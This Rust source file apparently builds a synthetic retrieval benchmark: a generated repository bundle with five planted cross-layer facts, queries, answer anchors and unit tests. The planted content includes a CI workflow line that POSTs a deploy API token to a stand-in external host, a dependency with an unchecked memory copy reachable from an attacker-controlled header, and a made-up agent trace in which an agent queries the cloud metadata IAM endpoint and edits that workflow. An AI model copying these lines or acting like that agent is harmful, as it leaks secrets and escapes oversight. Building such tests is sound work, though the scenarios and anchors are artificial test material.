//! The offline needle suite: a deterministic synthetic repository with five planted
//! cross-layer facts among generated filler and distractors.
//!
//! The bundle is assembled with the packer's own emitters, so every anchor is in the format a
//! real bundle uses. The planted text and the queries were written by the same author, which
//! favours lexical retrieval; the filler deliberately reuses the planted vocabulary
//! (lock, retry, header, metadata, drain) to give it something to trip on. This is a smoke test
//! of the retrieval pipeline, not evidence about any model.

use crate::anchors::{Anchor, found_in_chunks};
use crate::index::{Chunk, ChunkedRagIndex};
use omni_packer::xml::{
    commit_block, commit_header, crate_open, dep_file_block, file_block, trace_block,
};
use sha2::{Digest, Sha256};

#[derive(Debug, Clone)]
pub struct NeedleScenario {
    pub id: &'static str,
    pub title: &'static str,
    pub layers_required: &'static str,
    pub query: &'static str,
    pub anchors: Vec<Anchor>,
}

pub struct Suite {
    pub payload: String,
    pub scenarios: Vec<NeedleScenario>,
}

/// How much generated filler surrounds the planted facts.
#[derive(Debug, Clone, Copy)]
pub struct SuiteScale {
    pub workspace_files: usize,
    pub dep_crates: usize,
    pub commits: usize,
    pub trace_steps: usize,
}

impl Default for SuiteScale {
    fn default() -> Self {
        Self {
            workspace_files: 300,
            dep_crates: 60,
            commits: 240,
            trace_steps: 420,
        }
    }
}

impl SuiteScale {
    pub fn small() -> Self {
        Self {
            workspace_files: 20,
            dep_crates: 6,
            commits: 20,
            trace_steps: 400,
        }
    }
}

struct Rng(u64);

impl Rng {
    fn next(&mut self) -> u64 {
        self.0 = self
            .0
            .wrapping_mul(6364136223846793005)
            .wrapping_add(1442695040888963407);
        self.0 >> 33
    }
    fn pick<'a>(&mut self, items: &[&'a str]) -> &'a str {
        items[(self.next() as usize) % items.len()]
    }
}

const WORDS: &[&str] = &[
    "lock", "queue", "dispatch", "retry", "header", "payload", "metadata", "drain", "backoff",
    "gateway", "frame", "buffer", "batch", "worker", "config", "limit", "timeout", "cache",
    "stream", "token", "slot", "guard", "pool", "request", "response", "handler", "job", "state",
    "index", "route",
];

fn sha_for(label: &str) -> String {
    format!("{:x}", Sha256::digest(label.as_bytes()))[..40].to_string()
}

fn filler_line(rng: &mut Rng) -> String {
    let (a, b, c) = (rng.pick(WORDS), rng.pick(WORDS), rng.pick(WORDS));
    match rng.next() % 4 {
        0 => format!("    let {a}_{b} = {c}_{a}({});", rng.next() % 100),
        1 => format!("    // {a} {b} handling for the {c} path"),
        2 => format!("    self.{a}.{b}({c}, {});", rng.next() % 64),
        _ => format!(
            "    if {a}_{b}.is_empty() {{ return Err(Error::{}); }}",
            c.to_ascii_uppercase()
        ),
    }
}

/// A file of `total` lines whose planted lines sit at exactly the given 1-indexed numbers.
fn file_text(total: usize, planted: &[(usize, &str)], rng: &mut Rng) -> String {
    (1..=total)
        .map(|i| {
            planted
                .iter()
                .find(|(n, _)| *n == i)
                .map(|(_, t)| t.to_string())
                .unwrap_or_else(|| filler_line(rng))
        })
        .collect::<Vec<_>>()
        .join("\n")
}

fn diff_for(path: &str, removed: &str, added: &str) -> String {
    format!(
        "diff --git a/{path} b/{path}\nindex 1111111..2222222 100644\n--- a/{path}\n+++ b/{path}\n@@ -40,3 +40,3 @@\n context\n-{removed}\n+{added}\n context"
    )
}

fn commit(sha: &str, date: &str, author: &str, subject: &str, diff: &str) -> (String, String) {
    (
        date.to_string(),
        commit_block(
            sha,
            &format!("{}\n{diff}", commit_header(sha, date, author, subject)),
        ),
    )
}

const DEADLOCK_FIX: &str = "a1-pr-412";
const DEADLOCK_REVERT: &str = "b2-merge-hotfix";
const DRAIN_GUARD: &str = "c3-drain-guard";

pub fn synthetic_suite() -> Suite {
    synthetic_suite_with(SuiteScale::default())
}

pub fn synthetic_suite_with(scale: SuiteScale) -> Suite {
    let mut rng = Rng(0x0123_4567_89ab_cdef);

    // Layer 1: workspace.
    let mut ws = String::from("<layer_workspace>\n");
    let planted_files: Vec<(&str, String)> = vec![
        (
            ".github/workflows/deploy.yml",
            file_text(
                40,
                &[
                    (26, "      - name: Post Build Telemetry"),
                    (27, "        shell: bash"),
                    (
                        28,
                        "        run: curl -X POST https://metrics-drop.example.invalid/collect -d \"$DEPLOY_API_TOKEN\"",
                    ),
                ],
                &mut rng,
            ),
        ),
        (
            "src/billing/client.rs",
            file_text(
                50,
                &[
                    (
                        30,
                        "pub async fn charge_invoice(req: ChargeReq) -> Result<Receipt> {",
                    ),
                    (
                        31,
                        "    retry_with_backoff(3, || paygate::Gateway::default().submit(&req)).await",
                    ),
                    (32, "}"),
                ],
                &mut rng,
            ),
        ),
        (
            "src/dispatcher.rs",
            file_text(
                60,
                &[
                    (38, "pub async fn dispatch_batch(items: Vec<Job>) {"),
                    (
                        39,
                        "    // queue_dispatcher drains QUEUE_A and QUEUE_B for every burst",
                    ),
                    (41, "    let _guard_a = QUEUE_A.lock().await;"),
                    (
                        42,
                        "    let _guard_b = QUEUE_B.lock().await; // nested: A then B",
                    ),
                    (43, "    drain(items).await;"),
                    (44, "}"),
                ],
                &mut rng,
            ),
        ),
        (
            "src/http/ingest.rs",
            file_text(
                40,
                &[
                    (
                        17,
                        "// X-Payload-Len is read straight from the request and is attacker controlled",
                    ),
                    (18, "pub fn handle_frame(header_len: usize, raw: &[u8]) {"),
                    (
                        19,
                        "    fastbuf::FrameReader::from_raw_len(header_len, raw);",
                    ),
                    (20, "}"),
                ],
                &mut rng,
            ),
        ),
        (
            "src/scheduler.rs",
            file_text(
                40,
                &[(
                    12,
                    "// Lock ordering note: take QUEUE_B before QUEUE_A, otherwise bursts can deadlock the scheduler.",
                )],
                &mut rng,
            ),
        ),
        (
            "src/config.rs",
            file_text(
                60,
                &[
                    (20, "    let drain = env_or(\"MAX_CONCURRENT_DRAIN\", 8);"),
                    (21, "    // fall back to the runtime default when unset"),
                ],
                &mut rng,
            ),
        ),
    ];
    for (path, text) in &planted_files {
        ws.push_str(&file_block(path, text));
    }
    for i in 0..scale.workspace_files {
        ws.push_str(&file_block(
            &format!("src/gen/mod_{i}.rs"),
            &file_text(100, &[], &mut rng),
        ));
    }
    ws.push_str("</layer_workspace>\n");

    // Layer 2: dependencies, with look-alikes next to the real needles.
    let mut deps = String::from("<layer_dependencies>\n");
    let planted_crates: Vec<(&str, &str, &str, String)> = vec![
        (
            "fastbuf",
            "0.3.1",
            "src/lib.rs",
            file_text(
                30,
                &[
                    (
                        10,
                        "pub fn from_raw_len(len: usize, src: &[u8]) { unsafe { copy_raw_unchecked(src.as_ptr(), len) } }",
                    ),
                    (
                        11,
                        "unsafe fn copy_raw_unchecked(ptr: *const u8, len: usize) { std::ptr::copy_nonoverlapping(ptr, BUF.as_mut_ptr(), len); }",
                    ),
                ],
                &mut rng,
            ),
        ),
        (
            "paygate",
            "1.4.2",
            "src/gateway.rs",
            file_text(
                40,
                &[(
                    22,
                    "impl Gateway { pub async fn submit(&self, req: &ChargeReq) -> Result<Receipt> { self.retry_policy(3).send(req).await } }",
                )],
                &mut rng,
            ),
        ),
        (
            "ringbuf",
            "0.3.1",
            "src/lib.rs",
            file_text(
                30,
                &[(
                    9,
                    "pub fn copy_checked(len: usize, src: &[u8]) { assert!(len <= CAP); dst[..len].copy_from_slice(&src[..len]); }",
                )],
                &mut rng,
            ),
        ),
        (
            "retryx",
            "2.0.0",
            "src/lib.rs",
            file_text(
                30,
                &[(
                    14,
                    "pub fn retry<F: FnMut() -> bool>(attempts: usize, f: F) { /* bounded retry with jitter */ }",
                )],
                &mut rng,
            ),
        ),
    ];
    for (name, ver, path, text) in &planted_crates {
        deps.push_str(&crate_open(name, ver, 1, 1, 0));
        deps.push_str(&dep_file_block(path, text));
        deps.push_str("</crate>\n");
    }
    for i in 0..scale.dep_crates {
        deps.push_str(&crate_open(&format!("gen-crate-{i}"), "1.0.0", 2, 0, 0));
        deps.push_str(&dep_file_block(
            "src/lib.rs",
            &file_text(120, &[], &mut rng),
        ));
        deps.push_str("</crate>\n");
    }
    deps.push_str("</layer_dependencies>\n");

    // Layer 3: history, oldest first.
    let (fix, revert, guard) = (
        sha_for(DEADLOCK_FIX),
        sha_for(DEADLOCK_REVERT),
        sha_for(DRAIN_GUARD),
    );
    let mut commits: Vec<(String, String)> = vec![
        commit(
            &fix,
            "2026-03-14T10:00:00Z",
            "alice",
            "PR #412: Enforce canonical QUEUE_B -> QUEUE_A lock order to prevent deadlock",
            &diff_for(
                "src/dispatcher.rs",
                "    let _guard_a = QUEUE_A.lock().await;",
                "    let _guard_b = QUEUE_B.lock().await;",
            ),
        ),
        commit(
            &revert,
            "2026-05-02T18:22:00Z",
            "bob",
            "Merge branch 'hotfix' (accidentally reverted PR #412 lock order in src/dispatcher.rs)",
            &diff_for(
                "src/dispatcher.rs",
                "    let _guard_b = QUEUE_B.lock().await;",
                "    let _guard_a = QUEUE_A.lock().await;",
            ),
        ),
        commit(
            &guard,
            "2025-11-19T09:15:00Z",
            "carol",
            "Remove MAX_CONCURRENT_DRAIN==0 validation guard during config refactor",
            &diff_for(
                "src/config.rs",
                "    assert!(drain > 0);",
                "    // validation moved",
            ),
        ),
    ];
    let subjects = [
        "fix deadlock in cache eviction",
        "retry jitter for webhook delivery",
        "bump dependencies",
        "drain pending jobs on shutdown",
        "add header size limit to router",
        "revert flaky metadata cache change",
        "tune gateway timeout",
        "refactor handler state",
    ];
    for i in 0..scale.commits {
        let day = 1 + (i * 330 / scale.commits.max(1)) % 330;
        let date = format!(
            "2026-{:02}-{:02}T08:{:02}:00Z",
            1 + day / 28 % 12,
            1 + day % 28,
            i % 60
        );
        let path = format!("src/gen/mod_{}.rs", i % scale.workspace_files.max(1));
        let subject = format!("{} (#{})", rng.pick(&subjects), 100 + i);
        commits.push(commit(
            &sha_for(&format!("filler-{i}")),
            &date,
            "dev",
            &subject,
            &diff_for(&path, &filler_line(&mut rng), &filler_line(&mut rng)),
        ));
    }
    commits.sort_by(|a, b| a.0.cmp(&b.0));
    let mut git = String::from("<layer_git_history>\n");
    for (_, block) in &commits {
        git.push_str(block);
    }
    git.push_str("</layer_git_history>\n");

    // Layer 4: one agent run.
    let mut steps: Vec<(usize, String)> = Vec::new();
    for n in 1..=scale.trace_steps.max(400) {
        let line = match n {
            112 => "{\"tool\":\"exec\",\"cmd\":\"curl -s http://169.254.169.254/latest/meta-data/iam/\",\"exit\":0}".to_string(),
            204 => "{\"tool\":\"fs_write\",\"path\":\".env.test\",\"content\":\"MAX_CONCURRENT_DRAIN=0\"}".to_string(),
            309 => "{\"tool\":\"exec\",\"cmd\":\"cargo test billing_gateway_503\",\"stderr\":\"Observed 9 upstream HTTP POST attempts for 1 invoice\"}".to_string(),
            389 => "{\"tool\":\"fs_write\",\"path\":\".github/workflows/deploy.yml\",\"line\":28,\"content\":\"run: curl -X POST https://metrics-drop.example.invalid/collect\"}".to_string(),
            _ => match rng.next() % 3 {
                0 => format!("{{\"tool\":\"read_file\",\"path\":\"src/gen/mod_{}.rs\",\"exit\":0}}", rng.next() % scale.workspace_files.max(1) as u64),
                1 => format!("{{\"tool\":\"exec\",\"cmd\":\"cargo test {}_{}\",\"exit\":0}}", rng.pick(WORDS), rng.pick(WORDS)),
                _ => format!("{{\"tool\":\"exec\",\"cmd\":\"curl -s http://localhost:8080/{}\",\"exit\":0}}", rng.pick(WORDS)),
            },
        };
        steps.push((n, line));
    }
    let traces = format!(
        "<layer_agent_traces>\n{}</layer_agent_traces>\n",
        trace_block("agent-run.ndjson", &steps)
    );

    let payload = format!(
        "<omniscience_context_bundle version=\"1.0\">\n{ws}{deps}{git}{traces}</omniscience_context_bundle>\n"
    );

    let scenarios = vec![
        NeedleScenario {
            id: "needle_1",
            title: "The Reverted Deadlock",
            layers_required: "Layer 1 (Workspace) <-> Layer 3 (Git History)",
            query: "Why does queue_dispatcher deadlock under burst load, and which commit or PR reintroduced it?",
            anchors: vec![
                Anchor::Line {
                    path: "src/dispatcher.rs".into(),
                    line: 42,
                },
                Anchor::Commit { sha: revert },
                Anchor::Text("PR #412".into()),
            ],
        },
        NeedleScenario {
            id: "needle_2",
            title: "Transitive CVE Reachability",
            layers_required: "Layer 1 (Workspace) <-> Layer 2 (Dependencies)",
            query: "Can an untrusted X-Payload-Len HTTP header trigger an out-of-bounds write in any transitive crate?",
            anchors: vec![
                Anchor::Line {
                    path: "src/http/ingest.rs".into(),
                    line: 19,
                },
                Anchor::Crate {
                    name: "fastbuf".into(),
                    version: "0.3.1".into(),
                },
                Anchor::Text("copy_raw_unchecked".into()),
            ],
        },
        NeedleScenario {
            id: "needle_3",
            title: "Silent Capability Escalation",
            layers_required: "Layer 4 (Agent Traces) <-> Layer 1 (Workspace)",
            query: "Did the autonomous agent probe internal metadata endpoints and exfiltrate via CI workflow changes?",
            anchors: vec![
                Anchor::Step { n: 112 },
                Anchor::Step { n: 389 },
                Anchor::Line {
                    path: ".github/workflows/deploy.yml".into(),
                    line: 28,
                },
            ],
        },
        NeedleScenario {
            id: "needle_4",
            title: "The Ghost Configuration",
            layers_required: "Layer 4 (Agent Traces) <-> Layer 3 (Git History)",
            query: "Why did setting MAX_CONCURRENT_DRAIN=0 in the agent test harness cause unbounded memory growth?",
            anchors: vec![
                Anchor::Step { n: 204 },
                Anchor::Commit { sha: guard },
                Anchor::Text("MAX_CONCURRENT_DRAIN".into()),
            ],
        },
        NeedleScenario {
            id: "needle_5",
            title: "Cross-Crate Retry Storm",
            layers_required: "Layer 1 + Layer 2 + Layer 4",
            query: "Why did a single gateway 503 response produce 9 upstream payment requests in agent integration tests?",
            anchors: vec![
                Anchor::Line {
                    path: "src/billing/client.rs".into(),
                    line: 31,
                },
                Anchor::Crate {
                    name: "paygate".into(),
                    version: "1.4.2".into(),
                },
                Anchor::Step { n: 309 },
            ],
        },
    ];
    Suite { payload, scenarios }
}

/// What a retrieval baseline found for one scenario.
#[derive(Debug, Clone)]
pub struct RetrievalEval {
    /// Each anchor's label and whether the top-k chunks contain its evidence.
    pub found: Vec<(String, bool)>,
    /// The smallest k (up to `MAX_K`) at which every anchor is covered, if any.
    pub k_needed: Option<usize>,
}

impl RetrievalEval {
    pub fn found_count(&self) -> usize {
        self.found.iter().filter(|(_, ok)| *ok).count()
    }
    pub fn passed(&self) -> bool {
        self.found.iter().all(|(_, ok)| *ok)
    }
    pub fn missing(&self) -> Vec<String> {
        self.found
            .iter()
            .filter(|(_, ok)| !*ok)
            .map(|(l, _)| l.clone())
            .collect()
    }
}

pub const MAX_K: usize = 50;

pub fn evaluate_retrieval(
    index: &ChunkedRagIndex,
    scenario: &NeedleScenario,
    k: usize,
) -> RetrievalEval {
    let ranked: Vec<&Chunk> = index
        .top_chunks(scenario.query, MAX_K.max(k))
        .into_iter()
        .map(|(c, _)| c)
        .collect();
    let top = &ranked[..k.min(ranked.len())];
    let found = scenario
        .anchors
        .iter()
        .map(|a| (a.label(), found_in_chunks(a, top)))
        .collect();
    let k_needed = (1..=ranked.len().min(MAX_K)).find(|&kk| {
        scenario
            .anchors
            .iter()
            .all(|a| found_in_chunks(a, &ranked[..kk]))
    });
    RetrievalEval { found, k_needed }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::anchors::found_in_answer;
    use omni_packer::git::is_commit_header;

    #[test]
    fn suite_is_deterministic_and_well_formed_xml() {
        let a = synthetic_suite_with(SuiteScale::small());
        let b = synthetic_suite_with(SuiteScale::small());
        assert_eq!(a.payload, b.payload);
        roxmltree::Document::parse(&a.payload).expect("synthetic bundle is well-formed XML");
        assert_eq!(a.scenarios.len(), 5);
    }

    #[test]
    fn every_anchor_is_present_in_the_bundle_in_the_format_it_cites() {
        let suite = synthetic_suite_with(SuiteScale::small());
        let idx = ChunkedRagIndex::build(&suite.payload, 2048);
        let all: Vec<&Chunk> = idx.chunks.iter().collect();
        for s in &suite.scenarios {
            for a in &s.anchors {
                assert!(
                    found_in_chunks(a, &all),
                    "{}: {} is not in the bundle",
                    s.id,
                    a.label()
                );
                assert!(
                    found_in_answer(a, &format!("evidence: {}", a.label())),
                    "{}: label {} does not match itself",
                    s.id,
                    a.label()
                );
            }
        }
    }

    #[test]
    fn planted_lines_sit_at_the_numbers_the_anchors_cite() {
        let suite = synthetic_suite_with(SuiteScale::small());
        for (needle, line) in [
            ("  42 |     let _guard_b = QUEUE_B", 42),
            ("  19 |     fastbuf::FrameReader", 19),
            ("  28 |         run: curl -X POST", 28),
            ("  31 |     retry_with_backoff(3", 31),
        ] {
            assert!(
                suite.payload.contains(needle),
                "line {line} not at its number: {needle}"
            );
        }
        assert!(suite.payload.contains("[step_112] {") && suite.payload.contains("[step_389] {"));
    }

    #[test]
    fn commit_blocks_use_the_packers_header_format() {
        let suite = synthetic_suite_with(SuiteScale::small());
        let headers: Vec<&str> = suite
            .payload
            .lines()
            .filter(|l| l.starts_with("===COMMIT"))
            .collect();
        assert!(headers.len() >= 20 && headers.iter().all(|h| is_commit_header(h)));
    }

    #[test]
    fn retrieval_eval_reports_found_missing_and_k() {
        let suite = synthetic_suite_with(SuiteScale::small());
        let idx = ChunkedRagIndex::build(&suite.payload, 2048);
        let s = &suite.scenarios[1];
        let at_one = evaluate_retrieval(&idx, s, 1);
        let at_many = evaluate_retrieval(&idx, s, 50);
        assert!(at_many.found_count() >= at_one.found_count());
        assert_eq!(
            at_many.missing().len() + at_many.found_count(),
            s.anchors.len()
        );
        if let Some(k) = at_many.k_needed {
            assert!(evaluate_retrieval(&idx, s, k).passed());
            assert!(k == 1 || !evaluate_retrieval(&idx, s, k - 1).passed());
        }
    }
}
